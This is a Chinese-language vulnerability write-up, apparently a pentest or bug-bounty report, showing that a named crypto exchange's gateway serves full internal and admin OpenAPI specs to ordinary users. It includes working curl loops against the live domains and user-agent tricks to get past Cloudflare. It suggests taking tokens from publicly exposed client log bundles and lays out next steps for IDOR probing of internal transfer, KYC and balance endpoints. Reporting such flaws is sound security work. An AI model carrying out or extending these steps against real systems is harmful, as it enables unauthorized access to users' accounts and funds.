# BitradeX 网关：普通用户权限读取多服务全量 OpenAPI 规范

## 0. 结论

Spring Cloud Gateway 后的 springdoc 文档端点只校验「是否登录」，未校验「是否管理员 / 服务级权限」。
普通用户 accessToken（accountLevel=1）即可读取多个后端微服务的完整 OpenAPI：

| 入口 | 服务前缀 | 文档端点 | 大小 | paths | info.title |
|---|---|---|---|---|---|
| app | user | `/v1/user/v3/api-docs` | 186304 B | 160 | API - Service biz-user-impl |
| app | risk | `/v1/risk/v3/api-docs` | 68647 B | 55 | biz-risk-impl |
| app | invite | `/v1/invite/v3/api-docs` | 257585 B | 123 | invite-biz-impl |
| app | activity | `/v1/activity/v3/api-docs` | 231843 B | 113 | invite-activity-impl |
| app | otc | `/v1/otc/v3/api-docs` | 79319 B | 55 | OTC |
| www | spot fund | `/v1/spot/fund/v3/api-docs` | 35274 B | 21 | spot-biz-fund |
| www | spot balance | `/v1/spot/balance/v3/api-docs` | 123618 B | 68 | spot-biz-balance |

合计约 80 万字节。泄露内容包括全部 `/internal/*` 与 `/admin/*` 路径、参数、DTO 定义，
例如：

```
/internal/user/getUserInfoByUserId
/internal/user/kyc/{userId}
/internal/apikey/getByAccessKey
/admin/user-trade/export
/admin/user-trade/list
/admin/withdraw/audit/result
/admin/risk-tag
/admin/facebook/config
```

spot 资金面（本靶标最值得看的一份）：

```
/balance/transfer                # header: user-id, account-id（required）, FundUserTransferRequestDTO
/internal/user/transfer          # 用户间划转
/internal/transfer
/internal/account/transfer
/internal/visa-manual/refund-spot
/internal/balance/snapshot/custom
/internal/transfer-record
/internal/lever/balance
/internal/otc/balances
/internal/balance/total
```

文档本身不直接返回业务数据（普通 token 直打 internal 路径返回
`{"code":499,"msg":"Illegal request."}`，内部业务层另有保护），但把「代他人划转 / 调账 /
余额快照」的字段与身份头完整交给攻击者，为越权 / SSRF / 内网横向提供精确坐标。

## 1. 前置条件

- 任一有效普通用户 accessToken（JWT），放在 `Authorization: Bearer <token>`。
- 必须带浏览器 User-Agent，否则 Cloudflare 前置返回 456。
- 入口选择：
  - `app.bitradex.ai`：桌面浏览器 UA 即可，五个服务都在；
  - `www.bitradex.ai`：桌面 UA 对部分路径 444，用 iPhone/Android 移动端 UA 可通 `/v1/spot/*`。
- 无需管理员角色；本次 token 的 accountLevel=1。
- token 可取自已公开的客户端日志包（`static2.bitradex.co` 的 `app/user/rpt/*.zip` 内
  `Bearer ...` 明文），也可用自建账号；不复述真实凭据。

## 2. 阴性对照（证明不是公开文档）

```bash
curl -s -o /tmp/nodoc.json -w '%{http_code} %{size_download}\n' \
  -A 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1' \
  https://www.bitradex.ai/v1/spot/fund/v3/api-docs
```

返回：`HTTP 401` + 空体。

app 入口的形态不同（注意状态码会骗人）：

```bash
curl -s -o /tmp/nodoc.json -w '%{http_code}\n' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131 Safari/537.36' \
  https://app.bitradex.ai/v1/user/v3/api-docs
# HTTP 200 + {"code":401,"msg":"Token expire."}
```

判据要看 body，不能只看状态码。

## 3. 带普通用户 token 拉文档

```bash
TOKEN='<普通用户 accessToken>'
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1'

for svc in user risk invite activity otc; do
  curl -s -A "$UA" -H "Authorization: Bearer $TOKEN" -o "/tmp/$svc.json" \
    -w "$svc %{http_code} %{size_download}\n" \
    "https://app.bitradex.ai/v1/$svc/v3/api-docs"
done

for svc in fund balance; do
  curl -s -A "$UA" -H "Authorization: Bearer $TOKEN" -o "/tmp/spot-$svc.json" \
    -w "spot-$svc %{http_code} %{size_download}\n" \
    "https://www.bitradex.ai/v1/spot/$svc/v3/api-docs"
done
```

期望输出（实测）：

```
user 200 186304
risk 200 68647
invite 200 257585
activity 200 231843
otc 200 79319
spot-fund 200 35274
spot-balance 200 123618
```

## 4. 判据

- HTTP 200 且 `Content-Type: application/json`；
- body 含 `"openapi":"3.0.x"`；
- `.paths` 非空，且出现 `/internal/` 或 `/admin/` 前缀。

```bash
jq -r '.info.title, (.paths|keys|length)' /tmp/spot-fund.json
jq -r '.paths|keys[]' /tmp/spot-fund.json | grep -E '^/internal|^/admin|^/debug'
jq -r '.paths|keys[]' /tmp/spot-balance.json | grep -E '^/internal|^/admin|^/debug'
```

spot-fund 里可直接看到转划接口的身份头契约（无需登录即可读到 schema 名）：

```json
{"openapi":"3.0.1","info":{"title":"spot-biz-fund"},
 "paths":{"/balance/transfer":{"post":{"operationId":"transfer","parameters":[
   {"name":"user-id","in":"header","required":true,"schema":{"type":"integer","format":"int64"}},
   {"name":"account-id","in":"header","required":true,"schema":{"type":"integer","format":"int64"}}]}}}}
```

## 5. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| Cloudflare 456 / 403 空页 | 未带浏览器 UA | 加完整浏览器 UA |
| 444 / 连接被重置（www） | 桌面 UA 被前置拒 | 换 iPhone/Android 移动端 UA，或改直连 app.bitradex.ai |
| `{"code":401,"msg":"Token expire."}` | token 过期 / 非本网关签发 | 换新 token；确认是同一网关的 accessToken |
| 404 / 网关兜底 | 服务前缀写错 | 从主站 JS 或网关报错枚举前缀 |
| 只试 `/swagger-ui.html` 无效 | springdoc 新版只挂 `/v3/api-docs` | 补试 `/v3/api-docs` |
| internal 路径返回 `{"code":499,"msg":"Illegal request."}` | 内部业务层独立校验（预期行为） | 本漏洞只拿契约；继续用文档字段做下一步探测 |

## 6. 拿到地图之后

- 只针对 `/internal/*`、`/admin/*` 做只读 GET 探测；不要直接调用 create/update/delete/
  transfer/audit 一类写接口。
- 优先验证 `getUserInfoByUserId`、`kyc/{userId}`、`getByAccessKey`、`transfer-record`
  一类带数字/字符串 ID 的读接口是否存在水平越权。
- 从 api-docs 的 `parameters` / `components.schemas` 提取字段名（尤其 `user-id`、
  `account-id` 这类身份头），作为参数 fuzz 与越权测试的种子。
- 同一套网关在多环境/多域名下常共用；对 app.bitradex.com、www.bitradex.ai 等兄弟入口
  复测同一路径，注意各自 UA 门槛不同。
- 资金面文档（fund/balance）与用户面文档（user/risk）互为补充：前者给「代他人划转」的
  字段与头，后者给 uid/KYC 查询坐标，两条拼起来才是完整的资金链路的探测起点。
